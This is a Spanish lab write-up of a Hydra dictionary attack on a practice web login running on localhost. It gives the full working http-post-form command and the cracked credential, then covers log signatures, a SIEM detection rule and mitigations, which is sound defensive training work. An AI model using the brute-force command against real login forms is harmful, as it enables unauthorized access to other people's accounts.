# Ataque de fuerza bruta a un login web con Hydra — y cómo detectarlo

> Laboratorio práctico documentado. Ejecutado en un entorno de entrenamiento **aislado y autorizado** (LabEx), contra un servidor web de práctica que corre en `localhost`. Ningún sistema real o de terceros fue atacado.

**Autor:** Ángel David Melo Féliz
**Área:** Blue Team · SOC · Seguridad defensiva
**Fecha:** diciembre 2026

---

## 1. Objetivo

Comprender, **de forma práctica**, cómo funciona un ataque de diccionario (una variante inteligente de la fuerza bruta) contra el formulario de inicio de sesión de una aplicación web, y —lo más importante para un analista de SOC— **qué huella deja ese ataque y cómo se detecta y mitiga**.

El ejercicio se hizo desde el lado ofensivo para entender al adversario, pero el valor profesional está en el análisis defensivo de la Sección 5 en adelante.

---

## 2. Entorno del laboratorio

| Elemento | Detalle |
|---|---|
| Plataforma | Entorno de entrenamiento aislado (LabEx) |
| Objetivo | Aplicación web de práctica en `http://localhost:8080` |
| Autorización | Entorno propio y controlado; práctica autorizada |
| Sistema | Linux (terminal Xfce) |
| Herramienta principal | Hydra v9.2 |

> **Nota ética:** la fuerza bruta solo se practica sobre sistemas propios o con autorización explícita por escrito. Hacerlo contra un sistema ajeno es ilegal.

---

## 3. Herramientas utilizadas

- **Hydra** — automatiza el envío de combinaciones usuario/contraseña contra un servicio.
- **head / cat** — inspección de archivos de texto (diccionarios y resultados).
- **echo** — creación de la lista de usuarios.
- Diccionario de contraseñas débiles comunes.

---

## 4. Procedimiento (fase ofensiva)

### 4.1 Revisión del diccionario de contraseñas

```bash
head -n 10 500-worst-passwords.txt
```

El diccionario contiene contraseñas débiles y muy usadas (`123456`, `password`, `qwerty`, etc.). Un ataque de diccionario prueba primero estas por ser las más probables, en lugar de recorrer todas las combinaciones posibles.

### 4.2 Lista de usuarios objetivo

```bash
echo -e "admin\nuser\nroot" > usernames.txt
cat usernames.txt
```

### 4.3 Lanzamiento del ataque contra la cuenta objetivo

```bash
hydra -l securityadmin -P passwords.txt localhost -s 8080 \
  http-post-form "/:username=^USER^&password=^PASS^:Invalid username or password" \
  -o hydra_results.txt
```

Desglose del comando:

| Parte | Significado |
|---|---|
| `-l securityadmin` | un único usuario objetivo (minúscula = valor único) |
| `-P passwords.txt` | archivo con la lista de contraseñas (mayúscula = archivo) |
| `localhost -s 8080` | servidor objetivo y puerto |
| `http-post-form "..."` | formulario web por POST: ruta, campos y mensaje de error de fallo |
| `^USER^` / `^PASS^` | comodines que Hydra sustituye por cada usuario y contraseña |
| `-o hydra_results.txt` | archivo de salida con los aciertos |

### 4.4 Resultado

```
[8080][http-post-form] host: localhost   login: securityadmin   password: magnum
1 of 1 target successfully completed, 1 valid password found
```

Hydra probó 500 contraseñas en segundos y descifró la credencial por ser una contraseña débil presente en el diccionario.

---

## 5. Perspectiva Blue Team: ¿cómo se ve este ataque desde el lado defensivo?

Este es el punto clave. Un ataque así **no es silencioso**: genera un patrón muy característico en los registros del servidor.

- **Volumen y velocidad anómalos:** cientos de peticiones `POST` al endpoint de login en pocos segundos.
- **Origen único:** casi todas las peticiones provienen de la misma dirección IP.
- **Mismo usuario, muchas contraseñas:** el campo `username` se repite mientras `password` cambia en cada intento.
- **Ráfaga de fallos seguida de un éxito:** muchísimos "login fallido" y, de repente, uno exitoso. Ese cambio es la señal más importante.

### Mapeo a MITRE ATT&CK

| Táctica | Técnica |
|---|---|
| Credential Access | **T1110 — Brute Force** (subtécnica T1110.001, *Password Guessing*) |

---

## 6. Idea de regla de detección

Lógica de detección (pseudocódigo para un SIEM):

```
SI (peticiones de login fallidas desde una misma IP de origen) >= 20
   EN una ventana de 1 minuto
ENTONCES generar alerta "Posible ataque de fuerza bruta a login web"
```

Y una alerta de **mayor severidad** cuando a esa ráfaga de fallos le sigue un **login exitoso** desde la misma IP: eso sugiere un ataque de fuerza bruta **que tuvo éxito** y debe escalarse de inmediato.

---

## 7. Mitigaciones

| Control | Por qué funciona |
|---|---|
| Contraseñas robustas y únicas | Si la clave no está en ningún diccionario, el ataque no la encuentra |
| Bloqueo de cuenta (account lockout) tras N fallos | Detiene el ataque en seco antes de agotar el diccionario |
| Rate limiting / retardo progresivo | Hace el ataque tan lento que deja de ser viable |
| MFA (autenticación multifactor) | La contraseña sola deja de ser suficiente para entrar |
| CAPTCHA tras varios fallos | Frena la automatización |
| Monitoreo y alertas en el SIEM | Permite detectar y responder, no solo prevenir |

---

## 8. Lecciones aprendidas

- **Leer siempre la salida de la herramienta.** Durante el ejercicio, Hydra reportó varias veces "0 valid password found" no porque las contraseñas fueran seguras, sino porque el comando tenía errores de sintaxis. La línea `(l:1/p:500)` revelaba cuántos usuarios y contraseñas se estaban cargando realmente. Un analista verifica sus insumos antes de culpar a la herramienta.
- **Mayúscula vs. minúscula en los flags** (`-L`/`-l`, `-P`/`-p`): mayúscula carga un archivo (lista); minúscula usa un único valor.
- **La precisión en la terminal importa:** un solo carácter equivocado (`\n` vs `/n`, `-s` vs `/s`, `1` vs `l`, `&` vs `%`) cambia por completo el resultado.
- **Un ataque ofensivo se entiende mejor cuando se piensa en su detección:** el verdadero objetivo defensivo no es ejecutar Hydra, sino reconocer su huella en los logs.

---

## 9. Conclusión

Las contraseñas débiles siguen siendo una de las vías de compromiso más explotadas, y las herramientas automatizadas las descifran en segundos. La defensa efectiva combina **prevención** (contraseñas fuertes, MFA, bloqueo de cuentas) con **detección** (monitoreo de intentos de login y alertas correlacionadas en el SIEM).
